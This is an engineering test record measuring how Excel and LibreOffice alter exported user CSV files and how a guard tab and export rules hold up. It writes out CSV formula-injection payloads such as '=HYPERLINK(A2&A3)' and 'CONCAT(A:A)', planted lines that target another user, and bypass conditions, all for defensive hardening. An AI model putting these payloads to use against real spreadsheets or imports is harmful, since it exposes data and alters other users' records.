# What Excel and LibreOffice do to the user file

Status: measured record, 2026-12-24. Card S5-P1. Card S5-B1 added each section from "A planted line" to "An export after a plain save". Card S5-W1 added "A long line" and the rule of a report. The file guard card added "A formula behind a split" on 2026-12-25. The line cut card added "A long line at a semicolon" on the same day.
Source: [Users S5 design](../superpowers/specs/2026-12-24-user-export-import-design.md), section 2 and row S5-P1 of section 16.

This record answers the four open facts of that section. It changes no product code. Card S5-B1 fixes the cell forms from it.

## Result

The guard tab works in both programs, with one exception in LibreOffice below. Each guarded form of the table stayed the same. The guarded forms of a second list of 882 texts stayed the same too. These results are for a program that opens and saves the CSV file. With an `.ods` file on the way, Excel turns the tab into a space. See "A guard that becomes a space".

Three points of the design do not hold:

- **Long numbers.** The design guards a number above 15 digits. Excel damages a number from 12 characters. It saved `123456789012` as `1.23457E+11`.
- **"Open the file as text".** The text import of Excel breaks each list cell into more rows.
- **A guard tab in the header line.** LibreOffice finds the separators from the content. When each line holds one guard tab, the header line too, LibreOffice splits the cells at the tabs. It then saved `004521` as `4521`. One space in each line does the same: it split `Ana Lee` into two cells. Five other signs do the same, for example the `/` of a unit path. See "A sign in every line".

## How the test ran

| Point                            | Excel                                                                          | LibreOffice Calc                                                                                                                                       |
| -------------------------------- | ------------------------------------------------------------------------------ | ------------------------------------------------------------------------------------------------------------------------------------------------------ |
| Version                          | 16.0.20625.20254 on Windows                                                    | 26.8.1.1 on Windows                                                                                                                                    |
| Regional setting                 | `en-US`: list separator comma, decimal point, date `M/d/yyyy`                  | `en-US`, from Windows                                                                                                                                  |
| Way of opening                   | `Workbooks.Open` with the regional setting of the computer and no other option | The start state of the import dialog: automatic separator and encoding, column type Standard, special numbers off, scientific numbers on, formulas off |
| What the program proposes        | The format CSV UTF-8                                                           | The filter options `44,34,76,1,,0,false,false,true,false,false,0,false,true,true,1`                                                                    |
| Save                             | Save As `CSV UTF-8` and `CSV (Comma delimited)`                                | Save in the same format with the same options                                                                                                          |
| Second case, each column as text | Text Import Wizard: comma, UTF-8, type Text                                    | Column type Text, `1/2/2/2/3/2` in the options                                                                                                         |
| Edit                             | Cell B53 from `Before` to `After`                                              | The same                                                                                                                                               |

Both programs ran hidden, through their automation interface. LibreOffice showed no dialog. The script read the start state of the dialog from the program, and the program resolved it to the options above.

The source has the byte order mark, the `CRLF` record ends, and the quotes that `csv.ts` wrote at that time. Today it also writes quotes around a cell with a `;` or a tab. See "A formula behind a split". The compare decodes a file as the import does, reads it with `createCsvReader`, and compares the bytes of each cell. For a file that the import refuses, it reads the cells as Windows-1252 or with a higher cell limit.

The files are in `libs/application-contracts/test-data/user-file-round-trip/`. Each folder holds one `source.csv` and the files that a program saved from it.

## Each cell form before and after

The values come from `every-form/source.csv`, `every-form/excel-utf8.csv`, and `every-form/libreoffice.csv`. "Same" means equal bytes. The guarded form is one tab and then the plain form. The header, the long text, and the last row hold another text after the tab. `␣` is a space at the edge of a cell, and `⏎` is a line break in a cell. The reader counts the guard tab, so the guarded long text holds 16,383 characters of the value.

| Group           | Plain form in the source                   | Excel, plain      | LibreOffice, plain          | Excel, guarded | LibreOffice, guarded |
| --------------- | ------------------------------------------ | ----------------- | --------------------------- | -------------- | -------------------- |
| Header          | `Plain form [Round_Trip.Plain_Form]`       | same              | same                        | same           | same                 |
| User ID         | `123456789012345678901`                    | **`1.23457E+20`** | **`1.23456789012346E+020`** | same           | same                 |
| User ID         | `ID-123456789012345678901`                 | same              | same                        | same           | same                 |
| User ID         | `a1b2c3d4e5f6`                             | same              | same                        | same           | same                 |
| User ID         | `ID-a1b2c3d4e5f6`                          | same              | same                        | same           | same                 |
| Text            | `004521`                                   | **`4521`**        | **`4521`**                  | same           | same                 |
| Text            | `0`                                        | same              | same                        | same           | same                 |
| Text            | `9876543210987654`                         | **`9.87654E+15`** | **`9.87654321098765E+015`** | same           | same                 |
| Text            | `1.23E+15`                                 | same              | **`1230000000000000`**      | same           | same                 |
| Text            | `1E5`                                      | **`1.00E+05`**    | **`100000`**                | same           | same                 |
| Text            | `+1 555 0100`                              | same              | same                        | same           | same                 |
| Text            | `(555) 0100`                               | same              | same                        | same           | same                 |
| Text            | `TRUE`                                     | same              | same                        | same           | same                 |
| Text            | `FALSE`                                    | same              | same                        | same           | same                 |
| Text            | `MAR1`                                     | **`1-Mar`**       | same                        | same           | same                 |
| Text            | `SEPT2`                                    | **`2-Sep`**       | same                        | same           | same                 |
| Text            | `1-2`                                      | **`2-Jan`**       | same                        | same           | same                 |
| Text            | `3/4`                                      | **`4-Mar`**       | same                        | same           | same                 |
| Text            | `1:30`                                     | same              | same                        | same           | same                 |
| Text            | `50%`                                      | same              | same                        | same           | same                 |
| Text            | `$5`                                       | **`$5␣`**         | same                        | same           | same                 |
| Text            | `Yes`                                      | same              | same                        | same           | same                 |
| Text            | `No`                                       | same              | same                        | same           | same                 |
| Text            | `Zoë Núñez`                                | same              | same                        | same           | same                 |
| Text            | `Robotics 🤖`                              | same              | same                        | same           | same                 |
| Text            | `␣North`                                   | same              | same                        | same           | same                 |
| Text            | `North␣`                                   | same              | same                        | same           | same                 |
| Text            | `6" ruler`                                 | same              | same                        | same           | same                 |
| Text            | `Lee, Ana`                                 | same              | same                        | same           | same                 |
| Text            | `ana.lee@example.org`                      | same              | same                        | same           | same                 |
| Text            | `/Students/Grade 9`                        | same              | same                        | same           | same                 |
| Date            | `2026-12-24`                               | **`12/24/2026`**  | same                        | same           | same                 |
| Date            | `2026-01-02`                               | **`1/2/2026`**    | same                        | same           | same                 |
| Number          | `12`                                       | same              | same                        | same           | same                 |
| Number          | `-12`                                      | same              | same                        | same           | same                 |
| Number          | `3.10`                                     | **`3.1`**         | **`3.1`**                   | same           | same                 |
| Number          | `1234567890123456`                         | **`1.23457E+15`** | same                        | same           | same                 |
| List            | `Chess⏎Robotics`                           | same              | same                        | same           | same                 |
| List            | `004521⏎004522`                            | same              | same                        | same           | same                 |
| List            | `Group 01` to `Group 50`, one on each line | same              | same                        | same           | same                 |
| List            | `Lee, Ana⏎Diaz, Leo`                       | same              | same                        | same           | same                 |
| Other list form | `Chess \| Robotics`                        | same              | same                        | same           | same                 |
| Other list form | `["Chess","Robotics"]`                     | same              | same                        | same           | same                 |
| Formula start   | `=1+1`                                     | **`2`**           | same                        | same           | same                 |
| Formula start   | `+1`                                       | **`1`**           | **`1`**                     | same           | same                 |
| Formula start   | `-1`                                       | same              | same                        | same           | same                 |
| Formula start   | `@a`                                       | same              | same                        | same           | same                 |
| Fixed text      | `[clear]`                                  | same              | same                        | same           | same                 |
| Fixed text      | `[read only]`                              | same              | same                        | same           | same                 |
| Fixed text      | empty                                      | same              | same                        | same           | same                 |
| Fixed text      | `1.aB3-dE5_gH7-jK9_mN1pQr`                 | same              | same                        | same           | same                 |
| Long text       | 16,384 characters                          | same              | same                        | same           | same                 |
| Edited row      | `Before`                                   | same              | same                        | same           | same                 |

## The other saved files

| File                                                                           | What changed                                                                                                                                                                                                                                                                                                                             |
| ------------------------------------------------------------------------------ | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `every-form/excel-utf8-edited.csv`, `libreoffice-edited.csv`                   | The edited cell. The bold plain cells of the table changed with it, all in other rows: 15 in Excel and 7 in LibreOffice. No other cell changed, and no guarded cell.                                                                                                                                                                     |
| `every-form/excel-comma.csv`, `excel-comma-edited.csv`                         | The encoding is Windows-1252 without a byte order mark. The emoji became `??`, plain and guarded. Each other cell equals the CSV UTF-8 file.                                                                                                                                                                                             |
| `every-form/excel-text-import.csv`, `excel-text-import-edited.csv`             | Each list cell with a line break, plain and guarded: 53 records became 157. The reader accepts this damaged file. No other cell changed, except the edited one.                                                                                                                                                                          |
| `every-form/libreoffice-text-import.csv`, `libreoffice-text-import-edited.csv` | Nothing in the first file, which equals the source byte for byte. Only the edited cell in the second file.                                                                                                                                                                                                                               |
| `every-form-quoted-guard/`                                                     | The source has quotes around each guarded cell. Both programs saved the same bytes as from `every-form/source.csv`. Excel writes these quotes itself, and LibreOffice removes them.                                                                                                                                                      |
| `long-cell/`                                                                   | The cells are plain ASCII. Excel kept 32,759 characters of each cell of 32,767. It put the rest into a new row and lost one character at the cut. LibreOffice kept both cells. The reader refuses each file, because a cell has more than 16,384 characters. Excel counts bytes and UTF-16 units, and not characters. See "A long cell". |
| `more-texts/`                                                                  | A list of 882 texts, plain and guarded. Excel changed 375 plain texts, and LibreOffice changed 59. No guarded text changed.                                                                                                                                                                                                              |
| `tab-in-every-line/`                                                           | Each line holds one guard tab without quotes. LibreOffice resolved the separators to comma and tab, `44/9`. Each guarded cell split in two and lost its guard.                                                                                                                                                                           |
| `tab-in-every-line-quoted/`                                                    | The same cells with quotes around each guarded cell. Nothing changed in the first save. LibreOffice wrote the tabs without quotes, so `libreoffice-second-save.csv` has the split cells.                                                                                                                                                 |
| `tab-below-header/`                                                            | The header line holds no tab. Nothing changed in the first and the second save of both programs.                                                                                                                                                                                                                                         |
| `space-in-every-line/`                                                         | Each line holds one space and no tab. LibreOffice resolved the separators to comma and space, `44/32`. It split the header `Full name` and both names.                                                                                                                                                                                   |
| `libreoffice-separated-by.csv` in the two folders with this file               | The options of the dialog choice "Separated by", which starts with comma, semicolon, and tab. A guard in quotes stayed. A guard without quotes split.                                                                                                                                                                                    |
| `planted-lines/`                                                               | Later lines of a cell became rows that name another user. See "A planted line".                                                                                                                                                                                                                                                          |
| `signs-in-every-line/`                                                         | Each line holds `/`, `:`, `;`, `\|`, and `\` once. LibreOffice split each line at each of them. See "A sign in every line".                                                                                                                                                                                                              |
| `signs-below-header/`                                                          | The same users, and no such sign in the header line. Nothing changed in the first and the second save of both programs.                                                                                                                                                                                                                  |
| `guard-as-a-space/`                                                            | Excel opened an `.ods` file of the export and saved it as CSV UTF-8. Each tab became a space. See "A guard that becomes a space".                                                                                                                                                                                                        |
| `line-feed-at-end/`                                                            | LibreOffice removed one line feed from the end of each cell that ends with one, also of a unit path. Excel kept it. A line feed at the start or in the middle of a cell stayed in both programs.                                                                                                                                         |
| `lost-letters/`                                                                | Excel saved the source as `CSV (Comma delimited)`, and LibreOffice saved it as Windows-1252. Each letter outside that set became `?`. The emoji became `??` in Excel and `?` in LibreOffice. See answer 3.                                                                                                                               |
| `lost-letters/excel-no-mark.csv`                                               | Excel opened the source without its byte order mark and saved it as CSV UTF-8. It read each letter outside ASCII in the wrong encoding. See answer 3.                                                                                                                                                                                    |
| `cell-limits/`                                                                 | Excel saved the cell of 32,769 bytes blank. LibreOffice put a line feed into a line of 16,368 characters. See "A long cell".                                                                                                                                                                                                             |
| `look-alike-characters/`                                                       | LibreOffice saved the source in US-ASCII. It wrote each of 251 characters as another ASCII character. See "A look-alike character".                                                                                                                                                                                                      |
| `look-alikes/`                                                                 | LibreOffice saved the source in US-ASCII, and the text import of Excel split that file. Lines with look-alike characters became rows that name another user. See "A look-alike character".                                                                                                                                               |

A plain Save of the edited file in Excel gives the bytes of `excel-utf8-edited.csv`. The older import Data > From Text (Legacy) gives the bytes of `excel-text-import.csv`.

## Answers

1. **Does the guard tab keep a text, a date, and a long number? Yes**, in both programs. **No** in LibreOffice for a file with one guard tab outside quotes in each line, the header line too. **No** in Excel for an `.ods` file, where the tab becomes a space.
2. **Does a list cell keep its line breaks and its order? Yes** for an opened file in both programs, also with 50 values. **No** for the text import of Excel. LibreOffice removes a line feed at the end of a cell, one in each save. Excel keeps it. The export writes `[read only]` for each such cell, also for a name and a unit path. See "A formula behind a split".
3. **Does a saved file stay UTF-8, with line ends and a byte order mark that the reader accepts? Yes** for `CSV UTF-8` of Excel and for LibreOffice. Both write the mark, `CRLF` after each record, `LF` in a cell, and a comma as separator. **No** for `CSV (Comma delimited)` of Excel when a cell holds a character outside ASCII:
   - Excel writes a character of Windows-1252, for example `é`, as one byte. The import refuses that file.
   - Excel writes each other character as `?`, and an emoji as `??`. A file with only such characters is then plain ASCII, and the reader accepts it. `lost-letters/excel-comma.csv` shows it.
   - A later save as `CSV UTF-8` keeps each `?`. Excel opened the refused file with the value `Zoë Wa??sa` and saved it as `CSV UTF-8`. The reader accepts the new file, which is not in the repository.
   - `CSV (MS-DOS)` wrote the same `?` for that source. `CSV (Macintosh)` wrote `ı` as one byte and each other letter of that source as `?`. These two files are not in the repository.
   - LibreOffice does the same when a person saves with the character set Windows-1252 or US-ASCII. It writes one `?` for an emoji. `lost-letters/libreoffice-windows-1252.csv` shows it.
   - **One rule finds each lost letter of these files.** The cell equals the stored text with `?` in place of one or more characters outside ASCII. The import refuses such a cell of an attribute. Excel wrote `?` or `??` for each of 65,507 characters outside Windows-1252, and the rule found each of them.
   - **A file without the byte order mark.** LibreOffice wrote no mark when the script saved an `.ods` file as CSV without filter options. The reader accepts that file. Excel opens it as Windows-1252, so `Zoë` becomes `ZoÃ«`. A save as `CSV UTF-8` keeps the wrong letters. `lost-letters/excel-no-mark.csv` shows it.
   - **One rule finds each wrong letter of such a file.** The cell equals the UTF-8 bytes of the stored text, read as Windows-1252. Excel wrote this form for each of 64,350 characters. The import refuses such a cell of an attribute.
   - **The limit: a unit path.** The two rules cover attributes only. A damaged path, for example `/Wa??sa`, reads as a new path. Card S5-W2 refuses a path that no unit has.
   - **The limit: a look-alike character.** In US-ASCII, LibreOffice wrote `Art – Music` as `Art - Music`. The import reads that as a new value. See "A look-alike character".
   - **The limit: another code page.** `CSV (MS-DOS)` writes `ë` as one byte of its own code page, and the import refuses that file. Excel opened the file as Windows-1252 and saved it as `CSV UTF-8`. The import then reads the new value `Zo‰`. These files are not in the repository.
4. **Do `ID-`, the checksum, `Yes`, `No`, `[clear]`, and `[read only]` stay the same? Yes**, in both programs and in each run, plain and guarded.
5. **Which plain texts does each program convert?** The table marks the texts of the card, and `more-texts/` gives the classes:
   - Both programs convert a text that is a number: `007`, `1.50`, `.5`, `+5`, `1e5`, `␣004521`. LibreOffice converted nothing else in this test.
   - Excel converts a sum of money, a percentage, and a number in brackets: `$5.5`, `50.5%`, `(5)`.
   - Excel converts dates and times: `6-8`, `1/2`, `9 A`, `01:30`. It converts a month name with a number: `MAR1`, `May 2026`, `1 Jan`, and also `Janu1`.
   - Excel runs a formula start. `=5` became `5`, `+1-555-0100` became `-654`, and `- item` became `#NAME?`.
   - Excel writes `true`, `false`, and `#n/a` in upper case.
   - A plain number without extra zeros stayed the same up to 11 characters in both programs, the minus sign not counted. Excel damaged each number from 12 characters. LibreOffice damaged some of them.
   - **One rule covers each changed text of both programs.** A text needs the guard when it holds a digit, when it starts with `=`, `+`, `-`, `@`, or `#`, or when it is `true` or `false` in any letter case. The rule also guards texts that no program changes. A check of 11,366 generated texts that the rule leaves out found no change. Its files are not in the repository.
   - A header with brackets needs no guard. 14 headers such as `2026 [Round_Trip.Header]` and `=1+1 [Round_Trip.Header]` stayed the same in both programs.
6. **When a form fails, which other form passed?**

| Form that failed                                      | Form that passed in both programs                                                                                                        |
| ----------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------- |
| A plain text, date, or number that a program converts | The guard tab                                                                                                                            |
| A plain user ID of 21 digits                          | `ID-` before the ID, and also the guard tab                                                                                              |
| A guard tab in each line, the header line too         | No guard tab in the header line passed two saves. Quotes around each guarded cell passed one save in LibreOffice.                        |
| `;`, `:`, `\|`, `\`, or `/` in each line              | No such sign in the header line passed two saves.                                                                                        |
| A list cell in the text import of Excel               | A list on one line, `Chess \| Robotics` or `["Chess","Robotics"]`                                                                        |
| An accent or an emoji in `CSV (Comma delimited)`      | `CSV UTF-8`                                                                                                                              |
| A cell of 32,767 characters, or of 32,769 UTF-8 bytes | A cell of at most 16,384 characters and 32,768 UTF-8 bytes. In a cell with two or more lines, each line has at most 16,367 UTF-16 units. |

## A planted line

Card S5-B1 measured this case with the same program versions and the same regional setting.

The text import of Excel starts a new row at each line end of a cell. A person who can edit one user can plant a line in a value or in a name. After the split, the line stands in the User ID column and asks for a change of another user.

`planted-lines/source.csv` holds 25 cases. The first column names the case, and the planted line asks to suspend the user `ID-9`. The source has the guard tab and no other protection. Row 2 holds the user `ID-line`. The table shows the User ID that the import reads from the new row. A dash means that the row names no user.

| Later line of a cell                            | Excel, type Text | Excel, type General | LibreOffice, text delimiter `'` |
| ----------------------------------------------- | ---------------- | ------------------- | ------------------------------- |
| `ID-9` in a list, in a name, and in a unit path | `ID-9`           | `ID-9`              | `ID-9`                          |
| A tab, then `ID-9`                              | `ID-9`           | `ID-9`              | `ID-9`                          |
| A space, then `ID-9`                            | -                | -                   | `ID-9`                          |
| `"ID-9`                                         | `ID-9`           | `ID-9`              | -                               |
| `'ID-9'`                                        | -                | -                   | `ID-9`                          |
| `=CHAR(73)&CHAR(68)&CHAR(45)&9`                 | -                | `ID-9`              | `ID-9`                          |
| The same formula after `+` or `@`               | -                | `ID-9`              | -                               |
| `"`, then the formula with `=`                  | -                | `ID-9`              | -                               |
| A space, then the formula with `=`              | -                | -                   | `ID-9`                          |
| `=A2` and `=2:2`                                | -                | `ID-line`           | `ID-line`                       |
| `-A2`, `+1 555 0100`, and `+1-555-0100`         | -                | -                   | -                               |
| `x`, then U+2028, then `ID-9`                   | -                | -                   | -                               |

- The Excel files come from the Text Import Wizard with the comma as separator. The LibreOffice file comes from the options "Trim spaces" and "Evaluate formulas", and from a save with the text delimiter `"`.
- With the text delimiter `"`, LibreOffice kept each cell in its row, also with "Separated by". Excel kept each cell in its row when it opened the file as CSV.
- A file that Excel split with the type Text ran the same formulas when Excel opened it as CSV.
- Only `CR` and `LF` started a new row. A vertical tab, a form feed, U+0085, U+2028, and U+2029 stayed in the cell. In an older character set, LibreOffice writes U+2028 and U+2029 as `LF` and `CR`. See "A look-alike character".
- 26 lines that hold only digits and the signs of a phone number, for example `+(2..2)`, stayed the same or became a number.

**One rule covers each planted line of both programs.** Take each cell of each later line, and remove its leading spaces, tabs, and quotes. The line is unsafe when the rest starts with `ID-` in any letter case, or with `=`, `+`, `-`, or `@`. A phone number and a number with a sign are safe. A tab ends a cell of the line too, and the text up to the first `;` counts as one more cell. See "A formula behind a split".

An export of 3,000 rows with hostile values and this rule named no other user in 17 files of both programs. The same rows without the rule named 242 in one file. These files are not in the repository.

The security review of card S5-B1 also ran Data > From Text/CSV (Power Query) in Excel. With `QuoteStyle.Csv`, each cell stayed the same. With `QuoteStyle.None`, a row split as in the text import, and no planted line named another user. These files are not in the repository.

**The rule needs User ID as the first column, as in an export.** Excel split two files with another column order. The header match refuses such a file. These files are not in the repository.

- The User ID column stood behind the Name column. The one-line value `ID-5` of a column after a list became the User ID of a new row.
- A list stood before the User ID column. The new row held the user, the Checksum, and only the last value of the list.

## A formula behind a split

The security review of card S5-W1 found this case. The file guard card (2026-12-25) measured it with the same program versions and the same regional setting, for the user files and the device files. The security review of the file guard card found the formulas that two cells build, and the formulas behind a tab.

The guard tab stands at the start of a cell. A split can put another part of the cell at the start of a cell of its own, and Excel then runs a formula there. Excel splits a file in two ways:

- **At `;`, in a Windows region with that list separator**, for example French (Canada), Germany, or Brazil. Excel then splits each line of a CSV file at `;` and not at the comma. So the last part of a cell, the comma, and the first part of the next cell become one cell. These three regions also have a decimal comma, so `5,5` is one number there.
- **At each line end of a cell, in the text import.** The closing quote of the cell then stands in its last line. When that line is empty or ends with a separator, the closing quote opens a new quoted cell. Each later quote of the row then has the opposite meaning, so the next cell splits at its commas.

A person picks the separators of the text import. Tab is the [default choice](https://www.ed.gov/sites/ed/files/about/inits/ed/edfacts/data-files/read-me-instructions.pdf), and a person can tick the comma and leave Tab. The guard tab is then a separator too.

This table shows the files that ran a formula before the rules. `=HYPERLINK(A2&A3)` showed texts of two other rows, and `CONCAT(A:A)` showed column A of all rows. `⏎` is a line end in a cell, and `⇥` is a tab. In the rows with "and a later cell", a later cell of the row holds `Art,=HYPERLINK(A2&A3),x`.

| Value                                                             | Way into Excel                       | Files that ran the formula                 |
| ----------------------------------------------------------------- | ------------------------------------ | ------------------------------------------ |
| `x;=HYPERLINK(A2&A3);y`                                           | Split at `;`                         | The edit file and the report of both kinds |
| `Room, near the door;+`, and `&CONCAT(A:A);y, z` in the next cell | Split at `;`                         | The edit file and the report of both kinds |
| `Room⏎+`, and `&CONCAT(B:B);y, z` in the next cell                | Split at `;`                         | Each file but the device edit file         |
| `Mon;+5`, and `&CONCAT(A:A);y` in the next cell                   | Split at `;`, with a decimal comma   | The edit file and the report of both kinds |
| `Loaner bag⏎+5,5&HYPERLINK(A2&A3)⏎Back in cart`                   | Split at `;`, with a decimal comma   | Each file but the device edit file         |
| `Room 4⏎` and a later cell                                        | Text import at the comma             | The edit file and the report of both kinds |
| `Room 4⏎near the door,` and a later cell                          | Text import at the comma             | The edit file and the report of both kinds |
| `Room 4⏎near the door;` and a later cell                          | Text import at the comma and at `;`  | The edit file and the report of both kinds |
| `x⏎=HYPERLINK(A2&A3)⏎y`                                           | Text import, and also a split at `;` | The device report                          |
| `Loaner bag⏎x y,=HYPERLINK(A2&A3),z⏎Back in cart 4`               | Text import at the comma             | The device edit file and the device report |
| `Loaner bag⏎-SUM(A2:A3)⏎Back in cart 4`                           | Text import, and also a split at `;` | The device edit file and the device report |
| `=HYPERLINK(A2&A3)`                                               | Text import at the comma and Tab     | The edit file and the report of both kinds |
| `x y⏎z w⇥` and a later cell                                       | Text import at the comma and Tab     | The edit file and the report of both kinds |
| `x y⏎z⇥=HYPERLINK(A2&A3)⇥y⏎end w`                                 | Text import at the comma and Tab     | Each file but the device edit file         |

**One rule covers all four files.** A cell leaves as `[read only]` in four cases:

- **A formula stands behind a `;`.** The part behind the sign starts with `=`, `+`, `-`, or `@`, after its spaces, tabs, and quotes. A phone number and a number with a sign are no formula alone.
- **The next cell can complete a formula.** The last part of the cell stands behind a `;`, or it is the last line of two or more. It starts with `+` or `-`, and it ends with an operator, for example `+` or `+5-`. With a letter, a digit, `)`, or `.` at its end the part stays, because the closing quote of the cell then breaks the formula.
- **The end of the cell opens a quote.** The cell ends with a `;`. Or it has two or more lines, and the last one is empty or ends with a comma or a tab. Quotes of the value behind that sign change nothing. A cell with one line that ends with a `;` opens a quote only at a split at `;`. See "A long line at a semicolon".
- **A later line starts a formula.** A comma, a `;`, or a tab ends a cell of the line, and each of these cells counts. The text up to the first `;` counts too, with its commas and tabs, because a split at `;` keeps them. A number with a space between two digits starts no formula, for example `+1 555 0100, ask for Ana`.

**The export also writes quotes around each cell with a `;` or a tab.** A guard tab in quotes separates nothing, so `=HYPERLINK(A2&A3)` stays a text when Tab is a separator. With a decimal comma, `Mon;+5` and `&CONCAT(A:A);y` gave the formula `=5&CONCAT(A:A)`. The closing quote now stands behind the `5`, and Excel reads no formula. The quotes change no saved file. Excel and LibreOffice saved 1,500 random users and 1,500 random devices, and each file has the same bytes as without these quotes.

**A list line with words stays in the device files**, for example `- charger missing` and `- charger missing, screen cracked`. After its minus sign, such a line holds only letters, digits, spaces, `.`, `,`, `/`, `-`, and an apostrophe behind a letter or a digit. No digit stands directly behind a letter, because that is the form of a cell name. The user files hold `[read only]` for such a line. Before the rules, the device edit file read the first cell of a later line only, and the device report read no later line.

**The test of the list lines.** Excel read 18,435 generated lines that stay: at the comma, at `;`, and at `;` with a decimal comma. It kept a line as text, or it showed `#NAME?`, or a number from the digits or the `TRUE` of the line. None of them read a cell or called a function. The first form of the rule read a line at its commas only. At `;`, `- charger,OFFSET(A2,1,0)` then became one formula with a call, and its cell showed `#NAME?`. This line now leaves as `[read only]`.

**The test of the files.** The real export steps wrote each file from made-up rows. Excel opened each file in eight ways. One way is a plain open. The others are the text import at the comma, at `;`, at the comma and `;`, at the comma and Tab, and at all three signs. The splits at `;` and at all three signs ran with a decimal comma too. A planted formula names a cell or calls a function.

| Files                                                                                         | The first form of the rule, which read each cell alone      | With the rule                     |
| --------------------------------------------------------------------------------------------- | ----------------------------------------------------------- | --------------------------------- |
| 28 files with the seven rows of the table that need two joined cells, a decimal comma, or Tab | A planted formula ran in 54 of 224 opens, as without a rule | No planted formula in 224 opens   |
| 299 files, each with one value of the table or a near one                                     | A planted formula ran in 235 of 2,392 opens                 | No planted formula in 2,392 opens |
| 96 random files, with 60 hostile rows in each                                                 | A planted formula ran in 65 of 160 opens, for 20 such files | No planted formula in 768 opens   |
| One file of rejected device rows from the real route, with 24 hostile rows                    | A planted formula ran in 5 of 8 opens                       | No planted formula in 8 opens     |

LibreOffice ran no formula at a plain open of the 395 list files and random files with the rule. It also ran none with its option "Evaluate formulas", which is off in the start state. These files are not in the repository.

**The cost.** Such an ordinary value leaves as `[read only]`. A report does not show it either. The grid shows it.

- A formula sign behind a `;`, for example `Room 4; @front desk` and `Bus 7; -late`. `Mon; Tue` and `+1 555 0100; +1 555 0101` stay.
- A sign alone at the end, for example `Blood type; +`, `Math; -`, and `Grade⏎+`. The same holds for a last line of hyphens, for example `Repaired⏎-----`, and for the last line `- charger -`.
- A later line with a phone number, a comma, and a text, when the digits have hyphens or no spaces between them, for example `+1-555-0100, ask for Ana`.
- A text that ends with a `;`, for example `Room 4;` and `ana.lee@example.org;`. `Room 4; ` with a space at its end stays.
- A text with an empty last line, or with a last line that ends with a comma or a tab. With one line such a text stays, for example `Room 4,`.
- In a device file, a later line such as `- room A2`, `- charger (missing)`, `- keys: two`, or `x y, @front desk`.

**The limits.**

- **A plain open in such a region is not tested.** The test did not change the Windows settings. The text import of Excel split the files at `;` alone, also with a decimal comma. A plain open of a copy with `sep=;` as its first line splits at `;` too, and it cuts a long line. See "A long line at a semicolon".
- **Tab as the only separator.** Excel ran the formula of `x⇥=HYPERLINK(A2&A3)⇥y` in all four files. The quotes around a cell then stand in the middle of a longer cell, and they protect nothing.
- **Another quote sign in the text import.** With the apostrophe or with no sign, the quotes of the file protect no cell. Excel ran `Art,=HYPERLINK(A2&A3),x` of all four files.
- **Another separator in the text import**, for example a colon or a space. The rule does not cover it.
- **Plain arithmetic.** On a later line, Excel showed `-654` for `+1-555-0100` and `-1` for `- TRUE`. Such a formula reads no cell.
- **The header of the device report has plain spaces.** LibreOffice took comma and space, `44/32`, for a report with four spaces in each line, with the rule and without it. "A sign in every line" shows the damage. The user report has no plain space in its header.
- **A device report with one column.** In the security review, Excel ran `Lee,=HYPERLINK(A2&A3)` of such a report after a save in LibreOffice. The user report has a rule for this case. See "A sign in every line".

## A look-alike character

Card S5-B1 measured this case with the same program versions and the same regional setting.

A person can save a CSV file in an older character set, for example Windows-1252. LibreOffice then writes some characters outside that set as the ASCII character that looks like them. Excel writes `?` for each of them. LibreOffice changes the characters first, and then it puts quotes around the cells.

`look-alike-characters/` holds the 251 characters that LibreOffice wrote as another ASCII character in US-ASCII. These characters matter for a planted line:

| ASCII character     | What LibreOffice writes as this character                          |
| ------------------- | ------------------------------------------------------------------ |
| Line feed or return | U+2028, U+2029, U+F10A, U+F10D                                     |
| Tab or space        | U+00A0, U+2000 to U+200A, U+F109, U+F120, U+FF00                   |
| `"`                 | U+201C to U+201F, U+2033, U+2036, U+F122, U+FF02                   |
| `'`                 | U+2018, U+2019, U+201B, U+2032, U+2035, U+F127, U+FF07             |
| `,`                 | U+201A, U+F12C, U+FF0C                                             |
| `I` or `i`          | U+2160, U+2170, U+F149, U+F169, U+FF29, U+FF49                     |
| `D` or `d`          | U+216E, U+217E, U+F144, U+F164, U+FF24, U+FF44                     |
| `-`                 | U+2010 to U+2015, U+2022 to U+2024, U+2027, U+2043, U+F12D, U+FF0D |
| `=`, `+`, or `@`    | U+F12B, U+F13D, U+F140, U+FF0B, U+FF1D, U+FF20                     |

U+F100 becomes a NUL, and Excel drops it. This character is not in the folder.

`look-alikes/source.csv` holds 45 cases, and one of them is the ASCII line `ID-9`. The text import of Excel split the UTF-8 source, and only the ASCII line named another user. After the save in US-ASCII, 33 cases did so with the column type Text, and 39 cases with the type General.

**One rule covers each of these lines.** The guard reads each cell twice: as it stands, and with the look-alike characters in ASCII. It needs both forms. For example, a wide comma ends a cell in the second form only. Another hyphen counts in `ID-` only, so a line that starts with a bullet or a dash stays editable. In Excel, 26 formulas that start with a minus sign gave a number, an error, or a text that starts with a number or `FALSE`. None gave a User ID.

**The test.** An export of 3,000 random rows held planted lines with look-alike characters. LibreOffice saved it in eight older character sets, and Excel split each file with both column types. LibreOffice also split the export itself with the text delimiter `'` and saved it in three of these sets. No row named another user in these 19 files. The same export without this rule gave three files with 53, 723, and 2,745 rows that name another user. These files are not in the repository.

**The limits.** Each one needs an older character set. The export has no guard against them:

- **A full-width sign at the start of a value.** A value with one line that starts with `＝`, `＋`, `－`, or `＠` and holds no digit takes no guard tab. After a save in Windows-1252, Excel ran `＝HYPERLINK(…)` at the next open. In the security review, Excel ran none of these signs in a UTF-8 file.
- **Other character sets.** In EUC-TW, ISO-2022-JP, and ISO-2022-CN, LibreOffice writes each character from U+E000 to U+F8FF as a NUL, and Excel drops it. In the set Symbol, U+F000 to U+F07F become ASCII characters. In Johab, U+8DF6 becomes `T` and a return. A planted line named another user in each of these five sets. The test did not check that the save dialog of LibreOffice offers them.
- **UTF-7.** In the security review, a person opened the export as UTF-7 and then split it. The text `Chess+AAo-ID-5,,,,SUSPENDED` named another user. A rule against it also refuses honest texts.

## A dropped character

Card S5-B1 measured this case with the same program versions and the same regional setting. The test put 104 control characters and invisible characters into a later line of a cell: before `ID-9`, inside `ID-9`, and before a formula. It also put each of them into a cell with one line. These files are not in the repository.

| Character                                                               | Excel and LibreOffice | An `.ods` file that LibreOffice wrote and read |
| ----------------------------------------------------------------------- | --------------------- | ---------------------------------------------- |
| U+0000 (NUL)                                                            | Dropped at each place | Dropped at each place                          |
| U+0001 to U+0008, U+000B, U+000C, U+000E to U+001F, U+FFFE, and U+FFFF  | Stayed                | Dropped at each place                          |
